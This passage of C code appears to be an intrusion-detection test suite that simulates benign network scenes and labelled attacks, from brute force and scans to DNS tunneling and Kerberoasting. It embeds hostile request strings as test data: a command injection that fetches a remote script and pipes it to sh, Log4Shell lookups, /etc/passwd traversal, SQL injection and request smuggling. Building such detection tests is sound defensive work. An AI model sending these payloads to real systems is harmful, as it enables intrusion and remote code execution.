0x14, 0xc6, 0xc5, 0x58, 0xee, 0x2c, 0x6c, 0x6d, 0xae, 0x6c, 0x31, 0x77, 0xcf, 0xae, 0x5d, 0xf0, 0x75, 0x9f, 0x80, 0x7e, 0x1a, 0x5f, 0xd7, 0xf7, 0xc0, 0x20, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0xe5, 0xca, 0x95, 0x2b, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0x6f, 0x75, 0xff, 0x19, 0xb3, 0xa4, 0x00, 0xc0, 0x0d, 0x00, 0x00};
    Conn k = open_conn(PC, 50020, NAS, 8080); up(&k, ask, (int)sizeof(ask)); for (int i = 0; i < (int)sizeof(reply); i += 1400) down(&k, reply + i, (int)sizeof(reply) - i < 1400 ? (int)sizeof(reply) - i : 1400); hang_up(&k);
}
static void o_upload_chunks(void) { http(PC, 50025, NAS, 80, "PUT /backup/notes.txt HTTP/1.1\r\nHost: n\r\nContent-Type: text/plain\r\nTransfer-Encoding: chunked\r\n\r\n1a\r\nselect * from a; drop table\r\n0\r\n\r\n", "HTTP/1.1 201 Created\r\nContent-Length: 0\r\n\r\n"); }
static void o_ssh_2222(void) { g_ssh_port = 2222; for (int i = 0; i < 20; i++) { ssh(PC, 42000 + i, NAS, i % 9 == 0, 1); T += 300; } g_ssh_port = 22; }
static void o_whoami(void) { http(PC, 50001, NAS, 80, "GET /api/v1/whoami HTTP/1.1\r\nHost: nas\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n{}"); }
static void o_search(void) {
    http(PC, 50010, NAS, 80, "GET /search?q=powershell+encoding+curl+wget HTTP/1.1\r\nHost: wiki\r\nUser-Agent: curl/8.5\r\nAccept-Encoding: gzip\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n");
    http(PC, 50011, NAS, 80, "POST /wiki/save HTTP/1.1\r\nHost: wiki\r\nContent-Type: text/plain\r\nContent-Length: 86\r\n\r\nLinux users are in /etc/passwd. Use cmd.exe on Windows, eval( ) in JS, #!/bin/sh in sh", "HTTP/1.1 200 OK\r\n\r\n");
}
static void o_webpage(void) {
    Conn k = open_conn(PC, 50002, NAS, 8080);
    say(&k, "GET / HTTP/1.1\r\nHost: nas\r\n\r\n");
    answer(&k, "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<html><head>");
    answer(&k, "<title>NAS</title><script src=app.js></script><script>eval(x)</script><img onerror=go()></head>");
    hang_up(&k);
}
static void o_call(void) { uint8_t b[160] = {0x80}; for (int i = 0; i < 3000; i++) { udp(PC, 50000, "203.0.113.80", 8801, b, 160); udp("203.0.113.80", 8801, PC, 50000, b, 160); T += 0.02; } }
static void o_vpn(void) { uint8_t b[1200] = {4}; for (int i = 0; i < 12000; i++) { udp("203.0.113.81", 51820, PC, 51820, b, 1200); if (i % 3 == 0) udp(PC, 51820, "203.0.113.81", 51820, b, 100); T += 0.001; } }
static void o_p2p(void) {
    for (int i = 0; i < 120; i++) {
        char d[20];
        snprintf(d, sizeof(d), "203.0.113.%d", 1 + i);
        int sp = 40000 + i, dp = 6881 + i * 37 % 20000;
        tcp(PC, sp, d, dp, 1, 0, SYN, NULL, 0);
        if (i % 3) { T += 0.05; tcp(d, dp, PC, sp, 1, 2, SYN | ACK, NULL, 0); tcp(PC, sp, d, dp, 2, 2, ACK, NULL, 0); }      /* a third is gone */
        T += 0.3;
    }
}
static void o_mysql(void) {      /* a web application: one connection for every page */
    static const uint8_t hello[] = "\x4a\0\0\0\x0a" "8.0.36\0aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", ok[] = "\x07\0\0\2\0\0\0\2\0\0\0";
    for (int i = 0; i < 300; i++) {
        Conn k = open_conn(NAS, 30000 + i, DC, 3306);
        down(&k, hello, 78); up(&k, hello, 60); down(&k, ok, 11); up(&k, "\x09\0\0\0\3SELECT 1", 13); down(&k, hello, 60);
        hang_up(&k); T += 0.2;
    }
}
static void o_ansible(void) { for (int i = 0; i < 60; i++) { ssh(DC, 30000 + i, i % 2 ? NAS : PC2, 1, 1); T += 4; } }
static void o_typo(void) { for (int i = 0; i < 4; i++) { ssh(PC, 30000 + i, DC, 2, i == 3); T += 15; } }
static void o_ntlm(void) {      /* Windows sign-in to an intranet page: two refusals belong to every success */
    for (int i = 0; i < 60; i++) {
        Conn k = open_conn(PC, 31000 + i, NAS, 80);
        say(&k, "GET /portal HTTP/1.1\r\nHost: intranet\r\n\r\n"); answer(&k, "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM\r\nContent-Length: 0\r\n\r\n");
        say(&k, "GET /portal HTTP/1.1\r\nHost: intranet\r\nAuthorization: NTLM TlRM\r\n\r\n"); answer(&k, "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM TlRM\r\nContent-Length: 0\r\n\r\n");
        say(&k, "GET /portal HTTP/1.1\r\nHost: intranet\r\nAuthorization: NTLM TlRN\r\n\r\n"); answer(&k, "HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n");
        hang_up(&k); T += 0.3;
    }
}
static void o_router_arp(void) { for (int i = 0; i < 90; i++) { char ip[20]; snprintf(ip, sizeof(ip), "192.168.50.%d", 100 + i); arp(GWM, 1, GWM, GW, "00:00:00:00:00:00", ip); T += i < 45 ? 2 : 0.1; } }
static void o_dhcp_pair(void) { for (int i = 0; i < 4; i++) { dhcp(DC, "192.168.50.99", GW); T += 1; dhcp(NAS, "192.168.50.98", GW); T += 30; } }
static void o_dhcp_vlan(void) {
    g_vlan = 60; dhcp("192.168.60.1", "192.168.60.31", "192.168.60.1"); g_vlan = 0;
    dhcp_to(DC, "10.20.0.31", "10.20.0.1", "10.20.0.1");
    dhcp(DC, "192.168.50.99", GW);
}
static void o_logon(void) {
    static const char *const s[][2] = {{"krbtgt", "LAB.EXAMPLE"}, {"cifs", "dc.lab.example"}, {"ldap", "dc.lab.example"}, {"host", "pc.lab.example"}, {"HTTP", "intranet.lab.example"}, {"cifs", "nas.lab.example"}, {"MSSQLSvc", "erp.lab.example:1433"}, {"DNS", "dc.lab.example"}};
    for (int r = 0; r < 3; r++) for (int i = 0; i < 8; i++) { ticket(PC, "ayse", s[i][0], s[i][1], i == 5 ? 23 : 18, 0); T += 0.3; }      /* one old NAS still takes RC4 */
}
static void o_tv(void) { for (int i = 0; i < 20; i++) { name_answer(TV, "224.0.0.251", 5353, "samsung-tv.local", TV); T += 1.5; } }
/* What a TV does while nobody watches it, and while somebody does. */
static void tls(const char *c, int cp, const char *s) { http(c, cp, s, 443, "\x16\3\1\1\1", "\x16\3\3\1\1"); }
static void o_tv_standby(void) {      /* three hours: one connection is kept open, others come by the minute */
    Conn keep = open_conn(TV, 40000, "203.0.113.20", 443);
    uint8_t b[60]; noise(b, sizeof(b)); b[0] = 0x17; b[1] = b[2] = 3;
    static const char *const names[] = {"osb-v1.samsungqbe.com", "time.samsungcloudsolution.com", "log-config.samsungacr.com", "gpm.samsungqbe.com"};
    for (int i = 0; i < 360; i++) {
        up(&keep, b, 60); down(&keep, b, 60);
        if (i % 2 == 0) { char ip[20]; snprintf(ip, sizeof(ip), "203.0.113.%d", 21 + i / 2 % 4); const char *p = ip; dns(TV, names[i / 2 % 4], &p, 1, 60); tls(TV, 41000 + i, ip); }
        T += 30;
    }
}
static void o_tv_ads(void) {          /* names that do not exist any more, or that a filter in the network takes away */
    for (int i = 0; i < 400; i++) { char n[60]; snprintf(n, sizeof(n), "ads%d.%s", i % 7, i % 3 ? "samsungads.com" : "smartclip.net"); dns(TV, n, NULL, -1, 0); T += 4; }
}
static void o_tv_lan(void) {          /* looks for phones and speakers; most have the door closed */
    static const int port[] = {8001, 9197, 8060, 7678};
    static const char ask[] = "M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: 3\r\nST: urn:dial-multiscreen-org:service:dial:1\r\n\r\n";
    static const char *const who[] = {PC, PC2, PC3, NAS, DC};
    for (int i = 0; i < 12; i++) {
        for (int k = 0; k < 20; k++) { udp(TV, 50100, "239.255.255.250", 1900, ask, (int)sizeof(ask) - 1); T += 0.05; }
        for (int k = 0; k < 20; k++) { const int cp = 42000 + i * 20 + k; tcp(TV, cp, who[k % 5], port[k / 5], 1, 0, SYN, NULL, 0); tcp(who[k % 5], port[k / 5], TV, cp, 0, 2, RST | ACK, NULL, 0); T += 0.1; }
        T += 300;
    }
}
static void o_tv_film(void) {         /* a film from 30 servers of a content network, over QUIC and TLS */
    uint8_t b[1350]; noise(b, sizeof(b)); b[0] = 0x43;
    for (int i = 0; i < 30; i++) {
        char ip[20], n[60]; snprintf(ip, sizeof(ip), "198.51.100.%d", 30 + i); snprintf(n, sizeof(n), "ipv4-c%03d-ist001-ix.1.oca.nflxvideo.net", i); const char *p = ip;
        dns(TV, n, &p, 1, 60); tls(TV, 43000 + i, ip);
        for (int k = 0; k < 300; k++) { udp(ip, 443, TV, 51000 + i, b, 1350); if (k % 8 == 0) udp(TV, 51000 + i, ip, 443, b, 40); T += 0.003; }
        T += 20;
    }
}
/* The search of another Ashwire, or of any inventory tool, as it is now: a slice at a time. */
static void o_inventory(void) {
    for (int i = 0; i < 120; i++) {
        for (int k = 0; k < 32; k++) { char ip[20]; snprintf(ip, sizeof(ip), "192.168.50.%d", 1 + (i * 32 + k) % 254); arp(lab_office[H_DC].mac, 1, lab_office[H_DC].mac, DC, "00:00:00:00:00:00", ip); T += 0.007; }
        T += 14.8;
    }
}
static void o_own_name(void) { for (int i = 0; i < 20; i++) { name_answer(PC3, PC, 5355, "desktop-muh", PC3); name_answer(PC3, PC, 137, "DESKTOP-MUH", PC3); T += 2; } }
static void o_tail(void) { Conn k = open_conn(PC, 51000, DC, 22); uint8_t b[36]; noise(b, 36); say(&k, "SSH-2.0-OpenSSH_10.6\r\n"); answer(&k, "SSH-2.0-OpenSSH_10.6\r\n"); for (int i = 0; i < 450; i++) { down(&k, b, 36); tcp(PC, 51000, DC, 22, k.cq, k.sq, ACK, NULL, 0); T += 1; } }
static void o_failed_xss(void) {      /* somebody on the internet tries, the server is not even impressed */
    http(NET, 50007, NAS, 80, "GET /?q=<script>alert(1)</script> HTTP/1.1\r\nHost: n\r\n\r\n", "HTTP/1.1 404 Not Found\r\n\r\n");
    T += 300;
    for (int i = 0; i < 200; i++) { char n[40]; snprintf(n, sizeof(n), "mail%d.example.org", i % 40); dns1(NAS, n); T += 0.03; }
}
static void o_busy_site(void) { for (int i = 0; i < 1500; i++) { char c[20]; snprintf(c, sizeof(c), "203.0.113.%d", 1 + i % 200); http(c, 20000 + i, NAS, 443, "\x16\3\1", "\x16\3\3"); } }
static void o_dump(void) {      /* an administrator copies a file with a shell script in it */
    Conn k = open_conn(PC, 52000, NAS, 9000);
    for (int i = 0; i < 40; i++) say(&k, "#!/bin/sh\nwget http://intranet/x\ncurl http://intranet/y\ncat /etc/passwd\npowershell -encoding utf8\n");
}
static void o_switched_off(void) { for (int i = 0; i < 80; i++) { tcp(PC, 42000 + i, PC2, 445, 1, 0, SYN, NULL, 0); T += 3; } }      /* a mapped drive of a PC that is off */
static void o_google(void) { for (int i = 0; i < 40; i++) { dns1(PC, "www.google.com"); ids_observe_beacon(PC, "203.0.113.10", (uint16_t)(50000 + i), 443, T, 300, "mtalk.google.com"); T += 60; } }
static void o_rdp_gateway(void) { uint8_t b[1400]; noise(b, sizeof(b)); for (int i = 0; i < 12; i++) { Conn k = open_conn(PC, 43000 + i, DC, 3389); up(&k, b, 300); for (int j = 0; j < 30; j++) down(&k, b, 1400); hang_up(&k); T += 20; } }

/* ------------------------------------------------------------------- attacks */

static void a_ssh_slow(void) { for (int i = 0; i < 180; i++) { ssh(PC, 20000 + i, DC, 1, 0); T += 20; } }
static void a_ssh_fast(void) { for (int i = 0; i < 40; i++) { ssh(PC, 20000 + i, DC, 3, 0); T += 0.2; } }
static void a_ssh_in(void) { for (int i = 0; i < 40; i++) { ssh(PC, 20000 + i, DC, 2, 0); T += 2; } ssh(PC, 21000, DC, 0, 1); }
static void a_mysql(void) {
    static const uint8_t no[] = "\x17\0\0\2\xff\x15\4#28000Access denied";
    for (int i = 0; i < 40; i++) { Conn k = open_conn(PC, 22000 + i, DC, 3306); down(&k, "\x0a\0\0\0\x0a" "8.0.36\0aa", 14); up(&k, "aaaaaaaaaaaaaaaaaaaaaaaaaaaaa", 29); down(&k, no, 27); hang_up(&k); T += 1; }
}
static void a_ftp(void) { for (int i = 0; i < 12; i++) { Conn k = open_conn(PC, 23000 + i, NAS, 21); answer(&k, "220 ready\r\n"); for (int j = 0; j < 3; j++) { say(&k, "USER admin\r\n"); answer(&k, "331 Password please\r\n"); say(&k, "PASS 123\r\n"); answer(&k, "530 Login incorrect.\r\n"); } hang_up(&k); T += 1; } }
static void a_smb(void) {
    uint8_t r[80] = {0, 0, 0, 72, 0xfe, 'S', 'M', 'B', 64, 0, 0, 0, 0x6d, 0, 0, 0xc0, 1, 0};
    for (int i = 0; i < 40; i++) { Conn k = open_conn(PC, 24000 + i, NAS, 445); up(&k, r, 76); down(&k, r, 76); hang_up(&k); T += 0.5; }
}
static void a_http_login(void) { for (int i = 0; i < 60; i++) { http(PC, 25000 + i, NAS, 80, "GET /admin HTTP/1.1\r\nHost: nas\r\nAuthorization: Basic YTpi\r\n\r\n", "HTTP/1.1 401 Unauthorized\r\nContent-Length: 0\r\n\r\n"); T += 0.2; } }
static void a_scan(void) { for (int i = 0; i < 120; i++) { tcp(PC, 41000, DC, 20 + i * 7, 1, 0, SYN, NULL, 0); tcp(DC, 20 + i * 7, PC, 41000, 0, 2, RST | ACK, NULL, 0); T += 0.02; } }
static void a_scan_silent(void) { for (int i = 0; i < 120; i++) { tcp(PC, 41000, DC, 20 + i * 7, 1, 0, SYN, NULL, 0); T += 0.005; } }
static void a_scan_half(void) {      /* nmap -sS against a machine with many services */
    for (int i = 0; i < 60; i++) { int p = 1000 + i * 3; tcp(PC, 41000, DC, p, 1, 0, SYN, NULL, 0); tcp(DC, p, PC, 41000, 0, 2, SYN | ACK, NULL, 0); tcp(PC, 41000, DC, p, 2, 0, RST, NULL, 0); T += 0.05; }
}
static void a_sweep(void) { for (int i = 0; i < 60; i++) { char d[20]; snprintf(d, sizeof(d), "192.168.50.%d", 100 + i); tcp(PC, 41000 + i, d, 445, 1, 0, SYN, NULL, 0); T += 0.1; } }
static void a_worm(void) { for (int i = 0; i < 100; i++) { char d[20]; snprintf(d, sizeof(d), "198.18.%d.%d", i, 7 + i); tcp(TV, 41000 + i, d, 23, 1, 0, SYN, NULL, 0); T += 0.1; } }
static void o_blocked_app(void) {     /* a phone whose app is blocked tries 18 times a second, and nobody answers */
    for (int i = 0; i < 1200; i++) { tcp(TV, 20000 + i, "203.0.113.63", 443, (uint32_t)i, 0, SYN, NULL, 0); T += 0.055; }
}
static void a_flood_out(void) { for (int i = 0; i < 12000; i++) { tcp(PC, 1024 + i, "203.0.113.9", 80, (uint32_t)i, 0, SYN, NULL, 0); T += 0.001; } }
static void a_flood_in(void) { for (int i = 0; i < 6000; i++) { char s[20]; snprintf(s, sizeof(s), "198.18.%d.%d", i % 250, 1 + i / 250); tcp(s, 1024 + i, NAS, 80, 1, 0, SYN, NULL, 0); tcp(NAS, 80, s, 1024 + i, 1, 2, SYN | ACK, NULL, 0); T += 0.002; } }
static void a_udp_flood(void) { uint8_t b[1000] = {0}; for (int i = 0; i < 20000; i++) { udp(PC, 5000, "203.0.113.9", 7777, b, 1000); T += 0.0005; } }
static void random_name(char *o, const char *tld) { int n = 10 + rand() % 6; for (int i = 0; i < n; i++) o[i] = (char)('a' + rand() % 26); strcpy(o + n, tld); }
static void a_dga(void) { char n[40]; for (int i = 0; i < 60; i++) { random_name(n, i % 2 ? ".com" : ".net"); dns(PC, n, NULL, -1, 0); T += 2; } }
static void a_dga_uk(void) { char n[40]; for (int i = 0; i < 60; i++) { random_name(n, i % 2 ? ".co.uk" : ".com.tr"); dns(PC, n, NULL, -1, 0); T += 2; } }
static void a_fastflux(void) {
    for (int i = 0; i < 12; i++) { char a[3][20]; const char *p[3]; for (int k = 0; k < 3; k++) { snprintf(a[k], 20, "%d.%d.%d.9", 11 + (i * 3 + k) * 5, 7 + i, 3 + k); p[k] = a[k]; } dns(PC, "login-secure.example", p, 3, 60); T += 40; }
}
static void a_tunnel(void) { for (int i = 0; i < 80; i++) { char n[120]; for (int k = 0; k < 48; k++) n[k] = "abcdefghijklmnopqrstuvwxyz234567"[rand() % 32]; snprintf(n + 48, 60, ".%d.t.exfil-lab.example", i); dns1(PC, n); T += 0.3; } }
static void a_kerberoast(void) { char h[40]; for (int i = 0; i < 9; i++) { snprintf(h, sizeof(h), "srv%d.lab.example", i); ticket(PC, "ayse", i % 2 ? "MSSQLSvc" : "HTTP", h, 23, 0); T += 0.4; } }
static void a_kerberoast_aes(void) { char h[40]; for (int i = 0; i < 40; i++) { snprintf(h, sizeof(h), "srv%d.lab.example", i); ticket(PC, "ayse", i % 2 ? "MSSQLSvc" : "HTTP", h, 18, 0); T += 0.2; } }
static void a_asrep(void) { char u[20]; for (int i = 0; i < 6; i++) { snprintf(u, sizeof(u), "svc%d", i); ticket(PC, u, "krbtgt", "LAB.EXAMPLE", 23, 1); T += 0.5; } }
static void a_responder(void) { static const char *const n[] = {"filesrv", "pritner", "intranett", "backup01"}; for (int i = 0; i < 4; i++) { name_answer(PC2, PC, 5355, n[i], PC2); name_answer(PC2, PC, 137, n[i], PC2); T += 20; } }
static void a_wpad(void) { name_answer(PC2, PC, 5355, "wpad", PC2); }
static void a_dhcp_unwatched(void) { const char *w[] = {PC, PC2}; ids_scope_set(w, 2); dhcp(GW, "192.168.50.99", GW); T += 5; dhcp(STRANGER, "192.168.50.99", STRANGER); }
static void a_dhcp_home(void) { dhcp(GW, "192.168.50.99", GW); T += 60; dhcp("192.168.1.1", "192.168.1.100", "192.168.1.1"); }
static void a_arp_unwatched(void) { const char *w[] = {DC, NAS}; ids_scope_set(w, 2); arp("02:1A:B0:00:00:66", 2, "02:1A:B0:00:00:66", GW, "A4:83:E7:10:00:41", PC); }
static void a_ssh_reverse(void) { Conn k = open_conn(PC, 51000, NET, 22); uint8_t b[76]; noise(b, 76); say(&k, "SSH-2.0-OpenSSH_10.6\r\n"); answer(&k, "SSH-2.0-OpenSSH_10.6\r\n"); for (int i = 0; i < 220; i++) { down(&k, b, 76); up(&k, b, 76); tcp(NET, 22, PC, 51000, k.sq, k.cq, ACK, NULL, 0); T += 0.5; } }
/* HTTP/2 as curl and browsers speak it, made with python-hpack: compressed header lines */
static void a_sqli_h2(void) {
    static const uint8_t ask[] = {0x50, 0x52, 0x49, 0x20, 0x2a, 0x20, 0x48, 0x54, 0x54, 0x50, 0x2f, 0x32, 0x2e, 0x30, 0x0d, 0x0a, 0x0d, 0x0a, 0x53, 0x4d, 0x0d, 0x0a, 0x0d, 0x0a, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x0e, 0x01, 0x05, 0x00, 0x00, 0x00, 0x01, 0x82, 0x84, 0x86, 0x41, 0x89, 0x44, 0xe7, 0xad, 0x72, 0xf9, 0x1d, 0x35, 0xd0, 0x5f, 0x00, 0x00, 0x28, 0x01, 0x05, 0x00, 0x00, 0x00, 0x03, 0x82, 0x44, 0xa3, 0x62, 0xbf, 0xf0, 0xd2, 0x40, 0x15, 0x44, 0x0e, 0x1a, 0x72, 0x6a, 0xd2, 0xa8, 0x81, 0xbb, 0x06, 0x7c, 0x17, 0xb7, 0xaa, 0x20, 0x5a, 0x82, 0xd9, 0xf5, 0x5f, 0x85, 0x44, 0x0c, 0x3b, 0x75, 0x68, 0x54, 0x40, 0x4f, 0x86, 0xbf}, reply[] = {0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x01, 0x04, 0x00, 0x00, 0x00, 0x01, 0x88, 0x00, 0x00, 0x02, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x68, 0x69, 0x00, 0x00, 0x01, 0x01, 0x04, 0x00, 0x00, 0x00, 0x03, 0x88, 0x00, 0x00, 0x03, 0x00, 0x01, 0x00, 0x00, 0x00, 0x03, 0x31, 0x2c, 0x32};
    Conn k = open_conn(NET, 50020, NAS, 8080); up(&k, ask, (int)sizeof(ask)); down(&k, reply, (int)sizeof(reply)); hang_up(&k);
}
static void a_command_gzip(void) {
    static const uint8_t z[] = {0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xcb, 0xc8, 0x2f, 0x2e, 0xb1, 0xb5, 0xd0, 0x03, 0x43, 0xeb, 0xe4, 0xc4, 0x12, 0x05, 0xfd, 0xd4, 0x92, 0x64, 0xfd, 0x82, 0xc4, 0xe2, 0xe2, 0xf2, 0x14, 0x00, 0x42, 0x7f, 0xb3, 0x0c, 0x1c, 0x00, 0x00, 0x00};
    char head[200];
    Conn k = open_conn(NET, 50021, NAS, 80);
    snprintf(head, sizeof(head), "POST /ping HTTP/1.1\r\nHost: n\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Encoding: gzip\r\nContent-Length: %d\r\n\r\n", (int)sizeof(z));
    say(&k, head); up(&k, z, (int)sizeof(z)); answer(&k, "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"); hang_up(&k);
}
static void a_sqli_chunks(void) {
    Conn k = open_conn(NET, 50022, NAS, 80);
    say(&k, "POST /login HTTP/1.1\r\nHost: n\r\nContent-Type: application/x-www-form-urlencoded\r\nTransfer-Encoding: chunked\r\n\r\n");
    static const char *const part[] = {"6", "user=a", "4", "' or", "3", " 'a", "5", "'='a&", "4", "pw=x", "0", ""};
    for (int i = 0; i < 12; i++) { say(&k, part[i]); say(&k, "\r\n"); }
    answer(&k, "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"); hang_up(&k);
}
static void a_smuggling(void) { http(NET, 50023, NAS, 80, "POST / HTTP/1.1\r\nHost: n\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG", "HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"); }
static void a_ssh_443(void) { Conn k = open_conn(PC, 50024, NET, 443); say(&k, "SSH-2.0-OpenSSH_10.6\r\n"); answer(&k, "SSH-2.0-OpenSSH_10.6\r\n"); hang_up(&k); }
static void a_ssh_2222(void) { g_ssh_port = 2222; for (int i = 0; i < 12; i++) { ssh(PC2, 41000 + i, NAS, 3, 0); T += 2; } g_ssh_port = 22; }
static void a_sqli(void) { http(NET, 50003, NAS, 80, "GET /p?id=1+UNION+ALL+SELECT+user,pw+FROM+t HTTP/1.1\r\nHost: n\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n"); }
static void a_sqli_body(void) { http(NET, 50008, NAS, 80, "POST /login HTTP/1.1\r\nHost: n\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 34\r\n\r\nuser=a%27+or+%27a%27%3D%27a&pw=x1", "HTTP/1.1 200 OK\r\n\r\n"); }
static void a_log4shell(void) { http(NET, 50006, NAS, 80, "GET / HTTP/1.1\r\nHost: n\r\nX-Api: ${${lower:j}ndi:ldap://x/a}\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n"); }
static void a_log4shell_plain(void) { http(NET, 50005, NAS, 80, "GET / HTTP/1.1\r\nHost: n\r\nUser-Agent: ${jndi:ldap://x/a}\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n"); }
static void a_traversal(void) { http(NET, 50009, NAS, 80, "GET /cgi/..%2f..%2f..%2f/etc/passwd HTTP/1.1\r\nHost: n\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n"); }
static void a_cmd(void) { http(NET, 50012, NAS, 80, "GET /ping?host=1.1.1.1;wget+http://198.51.100.9/x.sh|sh HTTP/1.1\r\nHost: n\r\n\r\n", "HTTP/1.1 200 OK\r\n\r\n"); }
static void a_gap(void) {      /* one segment is missing in the capture, later an attack is cut in two */
    static const char *const f = "GET /a HTTP/1.1\r\nHost: n\r\n\r\n";
    Conn k = open_conn(NET, 52000, NAS, 80);
    say(&k, f);
    k.cq += (uint32_t)strlen(f);
    for (int i = 0; i < 12; i++) { say(&k, f); T += 0.1; }
    say(&k, "GET /p?id=1+UNION+SE");
    say(&k, "LECT+user+FROM+t HTTP/1.1\r\nHost: n\r\n\r\n");
}
static void a_beacon_google(void) { for (int i = 0; i < 40; i++) { dns1(PC, i % 2 ? "www.google.com" : "intranet.example.com"); ids_observe_beacon(PC, NET, (uint16_t)(50000 + i), 443, T, 300, "www.google.com"); T += 60; } }
static void a_beacon_public_lan(void) {
    ids_set_network_range("193.140.50.0/24");
    ids_set_mac_context(SENSM, GWM, "193.140.50.1", "193.140.50.10");
    for (int i = 0; i < 40; i++) { ids_observe_beacon("193.140.50.5", NET, (uint16_t)(50000 + i), 443, T, 300, "upd.example.net"); T += 60; }
}
static void a_server_edge(void) {
    behavior_set_params(0, 1, 0);
    for (int i = 0; i < 90; i++) { char d[20]; snprintf(d, sizeof(d), "10.9.0.%d", i + 1); behavior_observe_flow_at(DC, d, 445, 6, IDS_DIR_LATERAL, 10, 0, 0, (time_t)T); T += 61; }
    ids_clear_alerts();
    behavior_observe_flow_at(DC, "10.9.1.200", 3389, 6, IDS_DIR_LATERAL, 10, 0, 0, (time_t)T);
}

/* -------------------------------------------------------------------- table */

typedef struct { const char *name; void (*run)(void); const char *sig, *who; AshSeverity at_least; } Scene;
#define ORDINARY(f, what) {what, f, NULL, NULL, 0}
#define ATTACK(f, what, sig, who, sev) {what, f, sig, who, ASH_SEV_##sev}

static const Scene k_scenes[] = {
    ORDINARY(o_comtr, "ordinary sites under .com.tr and .co.uk"),
    ORDINARY(o_blocked_app, "an app that is blocked keeps trying"),
    ORDINARY(o_loadbalancer, "a site behind eight load balancers"),
    ORDINARY(o_wpad, "a PC looks for a proxy that does not exist"),
    ORDINARY(o_ads, "pages full of advertising domains"),
    ORDINARY(o_mail, "a mail server asks block lists"),
    ORDINARY(o_whoami, "a program asks the NAS who it is"),
    ORDINARY(o_http2, "a wiki over HTTP/2, with gzip"),
    ORDINARY(o_upload_chunks, "notes are uploaded in chunks"),
    ORDINARY(o_ssh_2222, "an administrator with SSH on port 2222"),
    ORDINARY(o_search, "a wiki about PowerShell, curl and /etc/passwd"),
    ORDINARY(o_webpage, "a page from a web server on port 8080"),
    ORDINARY(o_dump, "a shell script is copied"),
    ORDINARY(o_call, "a voice call"),
    ORDINARY(o_vpn, "a fast VPN tunnel"),
    ORDINARY(o_p2p, "file sharing with 120 partners, a third of them gone"),
    ORDINARY(o_mysql, "a web application with a database connection per page"),
    ORDINARY(o_ansible, "60 automated SSH sign-ins that succeed"),
    ORDINARY(o_typo, "somebody mistypes the password a few times"),
    ORDINARY(o_ntlm, "Windows sign-in to an intranet page"),
    ORDINARY(o_router_arp, "the router refreshes its ARP table"),
    ORDINARY(o_dhcp_pair, "two DHCP servers that share the work"),
    ORDINARY(o_dhcp_vlan, "DHCP of other VLANs on a trunk mirror"),
    ORDINARY(o_logon, "three people sign in to Windows"),
    ORDINARY(o_tv, "a TV announces itself"),
    ORDINARY(o_tv_standby, "a TV in standby, three hours"),
    ORDINARY(o_tv_ads, "a TV asks for names that are gone"),
    ORDINARY(o_tv_lan, "a TV looks for phones and speakers"),
    ORDINARY(o_tv_film, "a TV plays a film"),
    ORDINARY(o_own_name, "a PC answers for its own name"),
    ORDINARY(o_tail, "a log file is watched over SSH"),
    ORDINARY(o_failed_xss, "a refused attack, later much DNS"),
    ORDINARY(o_busy_site, "a well visited web server"),
    ORDINARY(o_switched_off, "a PC that is switched off is looked for"),
    ORDINARY(o_rdp_gateway, "remote desktop sessions"),
    ORDINARY(o_google, "a phone reports to Google every minute"),

    ATTACK(a_ssh_slow, "SSH guessing, one try in 20 s", "SSH Brute Force", PC, HIGH),
    ATTACK(a_ssh_fast, "SSH guessing, fast", "SSH Brute Force", PC, CRITICAL),
    ATTACK(a_ssh_in, "SSH guessing that succeeds", "Login After Password Guessing", PC, CRITICAL),
    ATTACK(a_mysql, "MySQL guessing", "MySQL Brute Force", PC, HIGH),
    ATTACK(a_ftp, "FTP guessing", "FTP Brute Force", PC, HIGH),
    ATTACK(a_smb, "Windows file share guessing", "SMB Brute Force", PC, HIGH),
    ATTACK(a_http_login, "web login guessing", "Web Login Brute Force", PC, HIGH),
    ATTACK(a_scan, "port scan, closed ports", "Port Scan", PC, HIGH),
    ATTACK(a_scan_silent, "port scan, a firewall swallows it", "Port Scan", PC, HIGH),
    ATTACK(a_scan_half, "half-open scan of open ports", "Port Scan", PC, HIGH),
    ATTACK(a_sweep, "one port on 60 devices", "Horizontal Port Scan", PC, HIGH),
    ATTACK(a_worm, "an infected TV looks for telnet on the internet", "Horizontal Port Scan", TV, HIGH),
    ATTACK(a_flood_out, "an infected PC floods a web site", "SYN Flood", PC, HIGH),
    ATTACK(a_flood_in, "a flood from many addresses", "SYN Flood", NAS, CRITICAL),
    ATTACK(a_udp_flood, "a UDP flood that nobody answers", "UDP Flood", PC, MEDIUM),
    ATTACK(a_dga, "random domains that do not exist", "DGA", PC, CRITICAL),
    ATTACK(a_dga_uk, "random domains under .co.uk and .com.tr", "DGA", PC, CRITICAL),
    ATTACK(a_fastflux, "one name, 36 addresses in many networks", "Fast-Flux", PC, MEDIUM),
    ATTACK(a_tunnel, "data hidden in DNS names", "DNS Tunneling", PC, CRITICAL),
    ATTACK(a_kerberoast, "Kerberoasting with RC4", "Kerberoasting", PC, HIGH),
